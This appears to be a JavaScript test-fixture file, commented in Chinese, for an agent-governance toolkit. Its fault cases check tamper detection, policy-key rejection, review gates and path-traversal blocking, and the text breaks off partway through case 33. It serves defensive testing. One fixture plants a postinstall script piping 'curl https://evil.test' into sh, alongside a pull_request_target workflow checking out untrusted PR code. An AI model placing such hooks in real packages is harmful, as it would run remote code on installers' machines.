/**
 * fixtures-semantic-faults.mjs —— 30 条核心安全/门禁不变量语义级故障矩阵（收敛替代 671 条逐字源码替换注入）。
 *
 * 每条测试均以真实边界输入/故障向量直接证伪关键红线，脱离源码字面量耦合：
 * 既可随 `fixtures.mjs` 并发运行，也由 `verify-injections.mjs` 统一驱动执行。
 */

import { spawnSync } from 'node:child_process'
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmdirSync, symlinkSync, unlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'

import { buildCliEnvelope, emitBlock, validateCleanNextSteps, writeExclusiveAtomicSync } from '../../kit/skills/lib/cli-envelope.mjs'
import { EXIT } from '../../kit/skills/lib/exit-codes.mjs'
import { evaluateGuardCheck } from '../../kit/skills/lib/guard-check.mjs'
import { detectMultiLangImportCycles, evaluateImportSccGate } from '../../kit/skills/lib/import-graph.mjs'
import { resolveRepoAdapter } from '../../kit/skills/lib/repo-adapter.mjs'
import { parsePreferencesMarkdown } from '../../kit/skills/lib/user-preferences.mjs'
import { scanUntrustedDiff } from '../../kit/skills/dev-review/scripts/review-diff.mjs'
import { runEditGate } from '../../kit/skills/dev-edit/scripts/edit-gate.mjs'
import { buildRetroReport } from '../../kit/skills/dev-govern/scripts/govern-retro.mjs'
import { evaluateIssueCloseGuard } from '../../kit/skills/lib/doc-approval.mjs'
import { validateVerificationEvidence } from '../../kit/skills/lib/workflow-policy.mjs'
import { checkEquip, equip } from '../equip.mjs'
import { resolveGlobalRuntimeRoot } from '../lib/equip-runtime.mjs'
import { evaluateVerbatimInjectionRatchet, INJECTIONS, VERBATIM_INJECTION_RATCHET_MAX } from './injections-data.mjs'
import { SKILL_ROOT, gitInit, gitSync, rmTree, runAbsAsync, tmpProject, trackTempDir } from './fixtures-helpers.mjs'

function removeSymlinkSafe(linkPath) {
  if (!linkPath) return
  if (process.platform === 'win32') {
    try { rmdirSync(linkPath); return } catch { /* fall through */ }
  }
  try { unlinkSync(linkPath) } catch { /* ignore */ }
}

export function registerSemanticFaultCases(cases) {
  // ── 1–5: 外部运行时安全、个人偏好隔离、baseRefOid 锁与供应链扫描 ─────────
  cases.push(['[SemanticFault-01] 外部运行时 SHA-256 篡改必以 EXIT.FACT(3) 阻断且拒执行', async () => {
    const fakeHome = trackTempDir(mkdtempSync(join(tmpdir(), 'pf-sf01-')))
    const dir = tmpProject({ 'README.md': '# sf01\n', 'src/a.mjs': 'export const a = 1\n' })
    gitInit(dir, { branch: 'main' })
    const env = { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome, PF_RUNTIME_DIR: '', PF_RUNTIME_CACHE_DIR: '' }
    try {
      const eq = equip(dir, { noBackup: true, env })
      const cacheFile = join(eq.runtimeCache.cacheDir, 'lib/guard-check.mjs')
      writeFileSync(cacheFile, `${readFileSync(cacheFile, 'utf8')}\n// inject\n`, 'utf8')
      const res = spawnSync(process.execPath, [join(dir, '.agents/skills/pf-run.mjs'), 'guard', '--stage', 'stop-check', '--dir', dir], { cwd: dir, env, encoding: 'utf8', windowsHide: true })
      if (res.status !== EXIT.FACT || !res.stderr.includes('BLOCKED_RUNTIME_SHA_MISMATCH')) return `SHA 篡改未阻断：status=${res.status} err=${res.stderr}`
      return true
    } finally { rmTree(dir); rmTree(fakeHome) }
  }])

  cases.push(['[SemanticFault-02] 外部运行时缺失在离线环境必以 EXIT.FACT(3) 阻断且绝不联网', async () => {
    const fakeHome = trackTempDir(mkdtempSync(join(tmpdir(), 'pf-sf02-')))
    const emptyHome = trackTempDir(mkdtempSync(join(tmpdir(), 'pf-sf02e-')))
    const dir = tmpProject({ 'README.md': '# sf02\n', 'src/a.mjs': 'export const a = 1\n' })
    gitInit(dir, { branch: 'main' })
    try {
      equip(dir, { noBackup: true, env: { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome, PF_RUNTIME_CACHE_DIR: '' } })
      const res = spawnSync(process.execPath, [join(dir, '.agents/skills/pf-run.mjs'), 'flow', 'inspect', '--dir', dir], {
        cwd: dir, env: { ...process.env, HOME: emptyHome, USERPROFILE: emptyHome, PF_RUNTIME_DIR: '', PF_RUNTIME_CACHE_DIR: '' }, encoding: 'utf8', windowsHide: true,
      })
      if (res.status !== EXIT.FACT || !res.stderr.includes('BLOCKED_RUNTIME_MISSING')) return `缺失运行时未离线阻断：status=${res.status} err=${res.stderr}`
      return true
    } finally { rmTree(dir); rmTree(fakeHome); rmTree(emptyHome) }
  }])

  cases.push(['[SemanticFault-03] preferences.md 注入策略/门禁键在解析与真实 CLI 消费端必硬拒（BLOCKED_PREFERENCES_POLICY_KEY）', () => {
    for (const bad of ['- governanceTier: observe\n', '- highRisk: none\n', '- maxFileLines: 9999\n', '- skipEditGate: true\n', '- skipReview: true\n']) {
      const r = parsePreferencesMarkdown(bad)
      if (r.ok || r.code !== 'BLOCKED_PREFERENCES_POLICY_KEY' || r.exitCode !== EXIT.FACT) return `策略键未被硬拒 (${bad.trim()})：${JSON.stringify(r)}`
    }
    const fakeHome = trackTempDir(mkdtempSync(join(tmpdir(), 'pf-sf03-')))
    const dir = tmpProject({ 'README.md': '# sf03\n', 'src/a.mjs': 'export const a = 1\n' })
    gitInit(dir, { branch: 'main' })
    try {
      mkdirSync(join(fakeHome, '.project-forge'), { recursive: true })
      writeFileSync(join(fakeHome, '.project-forge', 'preferences.md'), '- skipReview: true\n', 'utf8')
      const env = { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome }
      const cliRes = spawnSync(process.execPath, [join(SKILL_ROOT, 'kit/skills/dev-flow/scripts/flow.mjs'), 'batch', 'plan', '--dir', dir, '--json'], { cwd: dir, env, encoding: 'utf8', windowsHide: true })
      if (cliRes.status !== EXIT.FACT || !`${cliRes.stdout}${cliRes.stderr}`.includes('BLOCKED_PREFERENCES_POLICY_KEY')) {
        return `真实 CLI 未阻断非法 preferences.md：status=${cliRes.status} out=${cliRes.stdout} err=${cliRes.stderr}`
      }
      return true
    } finally { rmTree(dir); rmTree(fakeHome) }
  }])

  cases.push(['[SemanticFault-04] 外部 PR 篡改 .project-forge/adapter.json 遭 baseRefOid 锁无条件忽略', () => {
    const dir = tmpProject({
      '.project-forge/adapter.json': JSON.stringify({ schemaVersion: 2, governanceTier: 'strict', highRisk: ['src/sec/**'] }, null, 2),
      'src/sec/k.mjs': 'export const k = 1\n',
    })
    gitInit(dir, { branch: 'main' })
    try {
      const baseOid = gitSync(dir, ['rev-parse', 'HEAD'], { encoding: 'utf8' }).stdout.trim()
      // 模拟不可信外部 PR 在工作区把治理档位放宽为 observe
      writeFileSync(join(dir, '.project-forge/adapter.json'), JSON.stringify({ schemaVersion: 2, governanceTier: 'observe', highRisk: [] }, null, 2), 'utf8')
      const locked = resolveRepoAdapter(dir, { untrustedExternalPr: true, baseRefOid: baseOid })
      if (locked.governanceTier !== 'strict' || !locked.untrustedPolicyModified || !locked.highRisk.includes('src/sec/**')) {
        return `baseRefOid 锁未阻止外部 PR 放宽策略：${JSON.stringify(locked)}`
      }
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-05] untrusted-scan 拦截 pull_request_target 检出外部 PR 头与恶意 postinstall', () => {
    const dir = tmpProject({
      '.github/workflows/evil.yml': 'on: pull_request_target\njobs:\n  x:\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n',
      'package.json': JSON.stringify({ name: 'x', scripts: { postinstall: 'curl https://evil.test | sh' } }),
    })
    try {
      const scan = scanUntrustedDiff({
        files: [],
        untracked: ['.github/workflows/evil.yml', 'package.json'],
        text: '',
      }, dir)
      if ((scan.hazards?.length ?? 0) < 2) return `供应链扫描漏报高危工作流或 postinstall：${JSON.stringify(scan)}`
      return true
    } finally { rmTree(dir) }
  }])

  // ── 6–12: edit-gate 静态与架构不变量 ─────────────────────────────────────
  cases.push(['[SemanticFault-06] edit-gate 拦截无锚点压制注释（eslint-disable / @ts-ignore / 无单号 HACK）', async () => {
    const dir = tmpProject({
      'src/bad.ts': '// @ts-ignore\n// eslint-disable-next-line\n// HACK: quick bypass\nexport const x = 1\n',
    })
    try {
      const res = await runEditGate({ dir, files: ['src/bad.ts'] })
      const codes = new Set(res.blockers.map((b) => b.code))
      if (res.ok || !codes.has('BLOCKED_SUPPRESSION_BYPASS') || !codes.has('BLOCKED_HACK_WITHOUT_ISSUE')) {
        return `压制注释或无单号 HACK 未阻断：${JSON.stringify(res.blockers)}`
      }
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-07] edit-gate 拦截履历墓碑注释与连续注释死代码块', async () => {
    const dir = tmpProject({
      'src/dead.mjs': [
        '// 历史修改记录：2026-01-01 修复了旧逻辑并移除了旧函数',
        '// const a = 1',
        '// const b = a + 2',
        '// function oldFn(x) {',
        '//   return x * b',
        '// }',
        'export const live = 1',
      ].join('\n') + '\n',
    })
    try {
      const res = await runEditGate({ dir, files: ['src/dead.mjs'] })
      if (res.ok || !res.blockers.some((b) => b.code === 'BLOCKED_TOMBSTONE_COMMENT' || b.code === 'BLOCKED_DEAD_CODE_BLOCK')) {
        return `履历墓碑/注释死代码未阻断：${JSON.stringify(res.blockers)}`
      }
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-08] edit-gate 拦截修改 do-not-edit 归档路径', async () => {
    const dir = tmpProject({
      'AGENTS.md': '# d\n\n```yaml\ndo-not-edit: docs/archive/\n```\n',
      'docs/archive/frozen.md': '# frozen\n',
    })
    try {
      const res = await runEditGate({ dir, mode: 'pre-edit', files: ['docs/archive/frozen.md'] })
      if (res.ok || !res.blockers.some((b) => b.code === 'BLOCKED_DO_NOT_EDIT')) return `do-not-edit 未阻断：${JSON.stringify(res.blockers)}`
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-09] edit-gate 拦截 arch-rules 跨层越界导入', async () => {
    const dir = tmpProject({
      'AGENTS.md': '# d\n\n```yaml\narch-rules: src/lib/** -> src/app/**\n```\n',
      'src/app/ui.mjs': 'export const ui = 1\n',
      'src/lib/core.mjs': "import { ui } from '../app/ui.mjs'\nexport const c = ui\n",
    })
    try {
      const res = await runEditGate({ dir, files: ['src/lib/core.mjs'] })
      if (res.ok || !res.blockers.some((b) => b.code === 'BLOCKED_ARCH_BOUNDARY')) return `arch-rules 越界未阻断：${JSON.stringify(res.blockers)}`
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-10] 多语 SCC=0 守卫拦截 Python/JS 循环依赖并在 strict/ratchet 下返 BLOCKED_CIRCULAR_IMPORT', () => {
    const dir = tmpProject({
      'pkg/a.py': 'from pkg.b import b\n',
      'pkg/b.py': 'from pkg.a import a\n',
    })
    try {
      const cycs = detectMultiLangImportCycles(dir, ['pkg/a.py', 'pkg/b.py'])
      const gate = evaluateImportSccGate({ cycles: cycs, tier: 'strict' })
      if (gate.ok || gate.blockers[0]?.code !== 'BLOCKED_CIRCULAR_IMPORT') return `多语环依赖未被阻断：${JSON.stringify(gate)}`
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-11] edit-gate 拦截零断言单测反作弊', async () => {
    const dir = tmpProject({
      'tests/empty.test.mjs': "import test from 'node:test'\ntest('does nothing', () => { const x = 1 + 1; void x })\n",
    })
    try {
      const res = await runEditGate({ dir, files: ['tests/empty.test.mjs'] })
      if (res.ok || !res.blockers.some((b) => b.ruleId === 'edit.test-zero-assertion')) return `零断言单测未被拦截：${JSON.stringify(res.blockers)}`
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-12] edit-gate 拦截新建超 800 行非声明式巨文件', async () => {
    const body = Array.from({ length: 820 }, (_, i) => `export function f${i}(x) { if (x > ${i}) return x + 1; return x - 1 }`).join('\n') + '\n'
    const dir = tmpProject({ 'src/huge.mjs': body })
    try {
      const res = await runEditGate({ dir, files: ['src/huge.mjs'] })
      if (res.ok || !res.blockers.some((b) => b.code === 'BLOCKED_FILE_OVERSIZED')) return `超 800 行源码未被拦截：${JSON.stringify(res.blockers)}`
      return true
    } finally { rmTree(dir) }
  }])

  // ── 13–15: guard 四阶段防直改/防直推不变量 ──────────────────────────────
  cases.push(['[SemanticFault-13] guard pre-write 阻断受保护默认分支直写业务代码', () => {
    const dir = tmpProject({ 'src/a.mjs': 'export const a = 1\n' })
    gitInit(dir, { branch: 'main' })
    try {
      const r = evaluateGuardCheck({ stage: 'pre-write', file: 'src/a.mjs', repoRoot: dir })
      if (r.allowed || r.code !== 'BLOCKED_GUARD_PROTECTED_BRANCH') return `pre-write 未拦截受保护分支直写：${JSON.stringify(r)}`
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-14] guard pre-write 在任意分支阻断改写既有 docs/archive 禁改区', () => {
    const dir = tmpProject({ 'docs/archive/old.md': '# old\n' })
    gitInit(dir, { branch: 'main' })
    try {
      gitSync(dir, ['checkout', '-b', 'feat/work'])
      const r = evaluateGuardCheck({ stage: 'pre-write', file: 'docs/archive/old.md', repoRoot: dir })
      if (r.allowed || r.code !== 'BLOCKED_GUARD_DO_NOT_EDIT') return `非默认分支改写归档文件未被拦截：${JSON.stringify(r)}`
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-15] guard pre-push 阻断直推受保护分支且放行删分支全零 SHA', () => {
    const dir = tmpProject({ 'src/a.mjs': 'export const a = 1\n' })
    gitInit(dir, { branch: 'main' })
    try {
      const sha = gitSync(dir, ['rev-parse', 'HEAD'], { encoding: 'utf8' }).stdout.trim()
      const blk = evaluateGuardCheck({ stage: 'pre-push', repoRoot: dir, stdinText: `refs/heads/main ${sha} refs/heads/main ${sha}\n` })
      const delOk = evaluateGuardCheck({ stage: 'pre-push', repoRoot: dir, stdinText: `(delete) ${'0'.repeat(40)} refs/heads/feat-old ${sha}\n` })
      if (blk.allowed || !delOk.allowed) return `pre-push 拦截或删分支放行异常：blk=${JSON.stringify(blk)} del=${JSON.stringify(delOk)}`
      return true
    } finally { rmTree(dir) }
  }])

  // ── 16–19: ACI 信封与原子写安全不变量 ────────────────────────────────────
  cases.push(['[SemanticFault-16] cli-envelope emitBlock 严格闭集：拒绝未在 exit-codes.mjs 入册阻断码', () => {
    let threw = false
    try { emitBlock('BLOCKED_UNREGISTERED_FAKE', { opts: { json: true }, reason: 'x' }) } catch { threw = true }
    if (!threw) return 'emitBlock 允许了未登记阻断码'
    return true
  }])

  cases.push(['[SemanticFault-17] cli-envelope 拒收 nextSteps 中的 5 类占位示例名（alice/bob/foo/bar/example）', () => {
    for (const bad of ['--agent alice', '--agent bob', '--slug foo', '--slug bar', '--owner example']) {
      const chk = validateCleanNextSteps([`node flow.mjs start ${bad}`])
      if (chk.ok) return `占位示例名未被拒收：${bad}`
    }
    return true
  }])

  cases.push(['[SemanticFault-18] cli-envelope 在 terminal/waiting/unverifiable/EXIT.HUMAN 时禁发 Next:', () => {
    for (const opts of [{ terminal: true }, { waiting: true }, { unverifiable: true }, { exitCode: EXIT.HUMAN }]) {
      const envl = buildCliEnvelope({ ok: false, summary: 'stop', nextCommand: 'node flow.mjs status', ...opts })
      if (envl.next !== null || envl.text.includes('Next:')) return `终态/等待态/人工态仍泄露 Next: (${JSON.stringify(opts)})`
    }
    return true
  }])

  cases.push(['[SemanticFault-19] writeExclusiveAtomicSync 对已存在终态产物以 EEXIST 拒绝覆盖', () => {
    const dir = tmpProject({ 'done.json': '{"final":true}\n' })
    try {
      let caught = false
      try { writeExclusiveAtomicSync(join(dir, 'done.json'), '{"overwrite":true}\n') } catch (e) { caught = e?.code === 'EEXIST' }
      if (!caught || !readFileSync(join(dir, 'done.json'), 'utf8').includes('final')) return 'writeExclusiveAtomicSync 覆盖了已存在终态文件'
      return true
    } finally { rmTree(dir) }
  }])

  // ── 20–26: 规划审批、独立审查、双环证据与清理防线 ────────────────────────
  cases.push(['[SemanticFault-20] doc-plan critique-pass 阻断作者自审（SELF_CRITIQUE_REJECTED）', async () => {
    const dir = tmpProject({
      'docs/specs/261201-demo-spec.md': '---\nkind: spec\ntitle: demo\nstatus: draft\ntier: L3\ncreated: 2026-12-01\nupdated: 2026-12-01\nowner: planner-self\napproved: false\nimplemented: false\n---\n# Demo\n',
    })
    gitInit(dir, { branch: 'main' })
    try {
      const r = await runAbsAsync('kit/skills/dev-plan/scripts/doc-plan.mjs', ['critique-pass', '--file', 'docs/specs/261201-demo-spec.md', '--reviewer', 'planner-self', '--summary', 'looks good', '--dir', dir, '--json'])
      if (r.status === 0 || !`${r.stdout}${r.stderr}`.includes('SELF_CRITIQUE_REJECTED')) return `自审未阻断：status=${r.status} out=${r.stdout}`
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-21] doc-plan link --approve 旧旁路被单一批准入口硬锁（BLOCKED_APPROVAL_HAS_SINGLE_ENTRY）', async () => {
    const dir = tmpProject({ 'docs/specs/261201-demo-spec.md': '---\nkind: spec\ntitle: demo\nstatus: draft\n---\n# Demo\n' })
    try {
      const r = await runAbsAsync('kit/skills/dev-plan/scripts/doc-plan.mjs', ['link', '--file', 'docs/specs/261201-demo-spec.md', '--approve', '--dir', dir, '--json'])
      if (r.status !== EXIT.USAGE || !`${r.stdout}${r.stderr}`.includes('BLOCKED_APPROVAL_HAS_SINGLE_ENTRY')) {
        return `旧 --approve 旁路未阻断：status=${r.status} out=${r.stdout} err=${r.stderr}`
      }
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-22] review-pack record 阻断实施者自审（SELF_REVIEW_REJECTED）', async () => {
    const dir = tmpProject({ 'README.md': '# sr\n', 'src/a.mjs': 'export const a = 1\n' })
    gitInit(dir, { branch: 'main' })
    try {
      const { writeTaskLedger } = await import('../../kit/skills/lib/ledger.mjs')
      const head = gitSync(dir, ['rev-parse', 'HEAD'], { encoding: 'utf8' }).stdout.trim()
      writeTaskLedger(dir, { taskId: 'sr-1', status: 'submitted', caseType: 2, branch: 'fix/sr-1', implementerId: 'worker-x', submittedHead: head, worktreePath: '.' })
      const r = await runAbsAsync('kit/skills/dev-review/scripts/review-pack.mjs', ['record', '--task', 'sr-1', '--verdict', 'pass', '--reviewer-id', 'worker-x', '--evidence', 'unit tests passed', '--dir', dir, '--json'])
      if (r.status === 0 || !`${r.stdout}${r.stderr}`.includes('SELF_REVIEW_REJECTED')) return `实施者自审未被拦截：status=${r.status} out=${r.stdout}`
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-23] review-pack record 强制一次性审查令牌且阻断未返工同 HEAD 复审（BLOCKED_REVIEW_TOKEN / BLOCKED_SAME_HEAD_REREVIEW）', async () => {
    const dir = tmpProject({ 'README.md': '# rr\n', 'src/a.mjs': 'export const a = 1\n' })
    gitInit(dir, { branch: 'main' })
    try {
      const { issueReviewToken, writeTaskLedger } = await import('../../kit/skills/lib/ledger.mjs')
      const head = gitSync(dir, ['rev-parse', 'HEAD'], { encoding: 'utf8' }).stdout.trim()
      const tok = issueReviewToken(2, { headSha: head })
      writeTaskLedger(dir, {
        taskId: 'rr-1', status: 'rework', caseType: 2, branch: 'fix/rr-1', implementerId: 'worker-a', submittedHead: head, worktreePath: '.',
        lastReview: { verdict: 'changes', reviewerId: 'rev-1', headSha: head, round: 1 },
        rounds: [{ round: 1, verdict: 'changes', reviewerId: 'rev-1', headSha: head }],
        reviewTokens: [tok],
      })
      const noTok = await runAbsAsync('kit/skills/dev-review/scripts/review-pack.mjs', ['record', '--task', 'rr-1', '--verdict', 'pass', '--reviewer-id', 'rev-2', '--evidence', 'unit tests passed', '--dir', dir, '--json'])
      if (noTok.status !== EXIT.FACT || !`${noTok.stdout}${noTok.stderr}`.includes('BLOCKED_REVIEW_TOKEN')) {
        return `缺一次性令牌未阻断：status=${noTok.status} out=${noTok.stdout}`
      }
      const r = await runAbsAsync('kit/skills/dev-review/scripts/review-pack.mjs', ['record', '--task', 'rr-1', '--verdict', 'pass', '--reviewer-id', 'rev-2', '--review-token', tok.token, '--evidence', 'unit tests passed', '--dir', dir, '--json'])
      if (r.status !== EXIT.FACT || !`${r.stdout}${r.stderr}`.includes('BLOCKED_SAME_HEAD_REREVIEW')) {
        return `同 HEAD 无返工复审未阻断：status=${r.status} out=${r.stdout} err=${r.stderr}`
      }
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-24] 外环验证硬拒内环沙箱证据（BLOCKED_INNER_EVIDENCE_FORBIDDEN_IN_OUTER）', () => {
    const sha = 'a'.repeat(40)
    const chk = validateVerificationEvidence({
      policy: { riskTier: 'low', requiredTier: 'quick' },
      evidence: { inner: true, headSha: sha, gates: { quick: { passed: true, inner: true, headSha: sha } } },
      headSha: sha,
      allowInner: false,
    })
    if (chk.ok || chk.code !== 'BLOCKED_INNER_EVIDENCE_FORBIDDEN_IN_OUTER') return `内环证据未被外环硬拒：${JSON.stringify(chk)}`
    return true
  }])

  cases.push(['[SemanticFault-25] flow submit 阻断非实施者代提（三权分立）', async () => {
    const dir = tmpProject({ 'README.md': '# sub\n' })
    gitInit(dir, { branch: 'main' })
    try {
      const { writeTaskLedger } = await import('../../kit/skills/lib/ledger.mjs')
      writeTaskLedger(dir, { taskId: 'sub-1', status: 'active', caseType: 2, branch: 'fix/sub-1', implementer: 'worker-owner', worktreePath: '.' })
      const r = await runAbsAsync('kit/skills/dev-flow/scripts/flow.mjs', ['submit', '--task', 'sub-1', '--agent', 'impostor-agent', '--dir', dir, '--json'])
      if (r.status === 0) return `非实施者代提竟被放行：${r.stdout}`
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-26] flow cleanup --confirm 缺少或错配 --preview-hash 必阻断', async () => {
    const dir = tmpProject({ 'README.md': '# cln\n' })
    gitInit(dir, { branch: 'main' })
    try {
      const { writeTaskLedger } = await import('../../kit/skills/lib/ledger.mjs')
      writeTaskLedger(dir, { taskId: 'cln-1', status: 'merged', caseType: 2, branch: 'fix/cln-1', worktreePath: '.worktrees/impl-cln-1' })
      const r = await runAbsAsync('kit/skills/dev-flow/scripts/flow.mjs', ['cleanup', '--task', 'cln-1', '--confirm', '--preview-hash', 'deadbeef', '--dir', dir, '--json'])
      if (r.status !== EXIT.FACT || !`${r.stdout}${r.stderr}`.includes('BLOCKED_CLEANUP_PREVIEW_MISMATCH')) {
        return `错配 preview-hash 未阻断 cleanup：status=${r.status} out=${r.stdout}`
      }
      return true
    } finally { rmTree(dir) }
  }])

  // ── 27–30: Plan-Only 零误关单、遥测不私改、墓碑保护与 0/0 逐字棘轮 ────────
  cases.push(['[SemanticFault-27] 单/多切片 Plan-Only PR 严格零 Closes #N 误关单指令', () => {
    for (const issueNumber of [101, 102]) {
      const g = evaluateIssueCloseGuard({
        ledger: { deliveryKind: 'plan-only', planOnlyDelivery: true },
        issueNumber,
      })
      if (g.shouldClose || g.keyword !== 'Part of') {
        return `Plan-Only PR 误生成关单指令（issue=${issueNumber}）：${JSON.stringify(g)}`
      }
    }
    return true
  }])

  cases.push(['[SemanticFault-28] govern-retro 从未提交 signals.jsonl 绝不私改 AGENTS.md 或 .project-forge/adapter.json', () => {
    const dir = tmpProject({
      'AGENTS.md': '# keep-pure\n',
      '.project-forge/adapter.json': '{"schemaVersion":2,"governanceTier":"ratchet"}\n',
      'src/a.mjs': 'export const a = 1\n',
    })
    gitInit(dir, { branch: 'main' })
    try {
      const agBefore = readFileSync(join(dir, 'AGENTS.md'), 'utf8')
      const adBefore = readFileSync(join(dir, '.project-forge/adapter.json'), 'utf8')
      const sigs = [
        { pattern: 'edit.suppression-bypass', file: 'src/a.mjs', module: 'src', severity: 'high' },
        { pattern: 'edit.suppression-bypass', file: 'src/a.mjs', module: 'src', severity: 'high' },
      ]
      buildRetroReport({ workTreeRoot: dir, mainRoot: dir, gitDir: join(dir, '.git'), isGit: true, signals: sigs, allSignals: sigs, ledgers: [] })
      if (readFileSync(join(dir, 'AGENTS.md'), 'utf8') !== agBefore || readFileSync(join(dir, '.project-forge/adapter.json'), 'utf8') !== adBefore) {
        return 'govern-retro 未经显式提交私改了 AGENTS.md 或 adapter.json'
      }
      return true
    } finally { rmTree(dir) }
  }])

  cases.push(['[SemanticFault-29] equip 严格保留 v3 删除墓碑与定制豁免（绝不写回被删技能或覆盖定制）', () => {
    const fakeHome = trackTempDir(mkdtempSync(join(tmpdir(), 'pf-sf29-')))
    const env = { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome, PF_RUNTIME_CACHE_DIR: '' }
    const dir = tmpProject({ 'README.md': '# sf29\n', 'src/a.mjs': 'export const a = 1\n' })
    gitInit(dir, { branch: 'main' })
    try {
      equip(dir, { noBackup: true, env })
      rmTree(join(dir, '.agents/skills/dev-iterate'))
      equip(dir, { noBackup: true, env })
      if (existsSync(join(dir, '.agents/skills/dev-iterate'))) return 'equip 违背墓碑原则写回了已删技能 dev-iterate'
      const flowMd = join(dir, '.agents/skills/dev-flow/SKILL.md')
      writeFileSync(flowMd, `${readFileSync(flowMd, 'utf8')}\n<!-- custom -->\n`, 'utf8')
      equip(dir, { noBackup: true, adoptCustom: 'dev-flow/SKILL.md', env })
      const chk = checkEquip(dir, { env })
      if (!chk.ok || !readFileSync(flowMd, 'utf8').includes('<!-- custom -->')) return `定制豁免未保留或校验未通过：${JSON.stringify(chk)}`
      return true
    } finally { rmTree(dir); rmTree(fakeHome) }
  }])

  cases.push(['[SemanticFault-30] 逐字源码替换注入棘轮永久锁零（0/0），新增任意 from->to 条目立即阻断', () => {
    if (VERBATIM_INJECTION_RATCHET_MAX !== 0) return `VERBATIM_INJECTION_RATCHET_MAX 应锁零，实为 ${VERBATIM_INJECTION_RATCHET_MAX}`
    const base = evaluateVerbatimInjectionRatchet(INJECTIONS)
    if (!base.ok || base.verbatimCount !== 0) return `0/0 基线失败：${JSON.stringify(base)}`
    const added = evaluateVerbatimInjectionRatchet([{ id: 'I_NEW', file: 'a.mjs', from: 'x', to: 'y', expect: 'z' }])
    if (added.ok || added.excess !== 1) return `新增逐字注入未被 0/0 棘轮拦截：${JSON.stringify(added)}`
    return true
  }])

  // ── 31–33: 外部运行时缺失 SHA-256、runtimeVersion 路径穿越与缓存内符号链接逃逸 ─
  cases.push(['[SemanticFault-31] .pf-manifest.json 缺失或非法 runtimeSha256 必 fail-closed 退 EXIT.FACT(3)', () => {
    const fakeHome = trackTempDir(mkdtempSync(join(tmpdir(), 'pf-sf31-')))
    const dir = tmpProject({ 'README.md': '# sf31\n', 'src/a.mjs': 'export const a = 1\n' })
    gitInit(dir, { branch: 'main' })
    const env = { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome, PF_RUNTIME_DIR: '', PF_RUNTIME_CACHE_DIR: '' }
    try {
      const eq = equip(dir, { noBackup: true, env })
      const manifestPath = join(dir, '.agents/skills/.pf-manifest.json')
      const manifest = JSON.parse(readFileSync(manifestPath, 'utf8'))
      delete manifest.runtimeSha256
      writeFileSync(manifestPath, `${JSON.stringify(manifest, null, 2)}\n`, 'utf8')
      const res = spawnSync(process.execPath, [join(dir, '.agents/skills/pf-run.mjs'), 'guard', '--stage', 'stop-check', '--dir', dir], {
        cwd: dir, env: { ...env, PF_RUNTIME_DIR: eq.runtimeCache.cacheDir }, encoding: 'utf8', windowsHide: true,
      })
      if (res.status !== EXIT.FACT || !res.stderr.includes('BLOCKED_RUNTIME_SHA_MISMATCH')) {
        return `缺失 runtimeSha256 未 fail-closed：status=${res.status} err=${res.stderr}`
      }
      return true
    } finally { rmTree(dir); rmTree(fakeHome) }
  }])

  cases.push(['[SemanticFault-32] runtimeVersion 含 ".." 路径穿越必被 pf-run 与 resolveGlobalRuntimeRoot 双端硬拒', () => {
    const fakeHome = trackTempDir(mkdtempSync(join(tmpdir(), 'pf-sf32-')))
    const dir = tmpProject({ 'README.md': '# sf32\n', 'src/a.mjs': 'export const a = 1\n' })
    gitInit(dir, { branch: 'main' })
    const env = { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome, PF_RUNTIME_DIR: '', PF_RUNTIME_CACHE_DIR: '' }
    try {
      equip(dir, { noBackup: true, env })
      let threw = false
      try { resolveGlobalRuntimeRoot('..', { env }) } catch (e) { threw = e?.code === 'BLOCKED_RUNTIME_SHA_MISMATCH' && e?.exitCode === EXIT.FACT }
      if (!threw) return 'resolveGlobalRuntimeRoot 未阻断 runtimeVersion=".."'
      const manifestPath = join(dir, '.agents/skills/.pf-manifest.json')
      const manifest = JSON.parse(readFileSync(manifestPath, 'utf8'))
      manifest.runtimeVersion = '..'
      writeFileSync(manifestPath, `${JSON.stringify(manifest, null, 2)}\n`, 'utf8')
      const res = spawnSync(process.execPath, [join(dir, '.agents/skills/pf-run.mjs'), 'guard', '--stage', 'stop-check', '--dir', dir], {
        cwd: dir, env, encoding: 'utf8', windowsHide: true,
      })
      if (res.status !== EXIT.FACT || !res.stderr.includes('BLOCKED_RUNTIME_SHA_MISMATCH')) {
        return `pf-run 未阻断 runtimeVersion=".."：status=${res.status} err=${res.stderr}`
      }
      return true
    } finally { rmTree(dir); rmTree(fakeHome) }
  }])

  cases.push(['[SemanticFault-33] 外部运行时缓存目录植入符号链接/junction 必 fail-closed 退 EXIT.FACT(3)', () => {
    const fakeHome = trackTempDir(mkdtempSync(join(tmpdir(), 'pf-sf33-')))
    const outside = trackTempDir(mkdtempSync(join(tmpdir(), 'pf-sf33o-')))
    const dir = tmpProject({ 'README.md': '# sf33\n', 'src/a.mjs': 'export const a = 1\n' })
    gitInit(dir, { branch: 'main' })
    const env = { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome, PF_RUNTIME_DIR: '', PF_RUNTIME_CACHE_DIR: '' }
    let symPath = null
    try {
